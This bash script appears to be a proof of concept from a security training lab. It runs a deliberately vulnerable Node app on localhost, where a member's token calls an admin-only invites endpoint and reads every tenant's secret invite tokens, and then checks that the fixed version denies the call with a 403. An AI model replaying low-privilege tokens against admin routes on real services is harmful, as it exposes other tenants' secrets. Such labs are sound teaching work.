#!/usr/bin/env bash
# ARES OWASP Lab 006 — Broken Function-Level Authorization — PoC
# Observable side effect: member Mallory calls the admin-only invites endpoint
# and receives every tenant's secret invite tokens. Fixed = 403 for non-admins.
# Scope: 127.0.0.1 only. Idempotent.
set -euo pipefail
cd "$(dirname "$0")"
PORT="${PORT:-4006}"
BASE="http://127.0.0.1:${PORT}"
SRV_PID=""
cleanup() { [ -n "$SRV_PID" ] && kill "$SRV_PID" 2>/dev/null; wait 2>/dev/null || true; }
trap cleanup EXIT
wait_up() { for _ in $(seq 1 50); do curl -s -o /dev/null "$BASE/api/admin/invites" -H 'Authorization: Bearer tok_admin' && return 0; sleep 0.1; done; return 1; }
start() { PORT="$PORT" node "$1/app.js" >/tmp/ares006_"$1".log 2>&1 & SRV_PID=$!; wait_up || { cat /tmp/ares006_"$1".log; exit 1; }; }
stop() { kill "$SRV_PID" 2>/dev/null || true; wait "$SRV_PID" 2>/dev/null || true; SRV_PID=""; sleep 0.3; }

echo "== [VULNERABLE] src/app.js =="
start src
echo "-- Legit admin lists invites (expected):"
curl -s "$BASE/api/admin/invites" -H 'Authorization: Bearer tok_admin'; echo
echo "-- Attack: member Mallory calls the same admin route:"
ATTACK=$(curl -s "$BASE/api/admin/invites" -H 'Authorization: Bearer tok_mallory')
echo "   $ATTACK"
if echo "$ATTACK" | grep -q 'inv_3f9c-GLOBEX-ADMIN'; then
  echo ">>> BFLA CONFIRMED: member read every tenant's secret invite tokens."
else
  echo ">>> not reproduced"; exit 1
fi
stop

echo
echo "== [FIXED] fixed/app.js =="
start fixed
echo "-- Admin still works:"
curl -s -w ' [HTTP %{http_code}]' "$BASE/api/admin/invites" -H 'Authorization: Bearer tok_admin' -o /dev/null; echo
echo "-- Member Mallory attempts the admin route:"
DEF=$(curl -s -w ' [HTTP %{http_code}]' "$BASE/api/admin/invites" -H 'Authorization: Bearer tok_mallory')
echo "   $DEF"
if echo "$DEF" | grep -q 'admin role required'; then
  echo ">>> FIX VERIFIED: non-admin denied (403); invite tokens not disclosed."
else
  echo ">>> FIX FAILED"; exit 1
fi
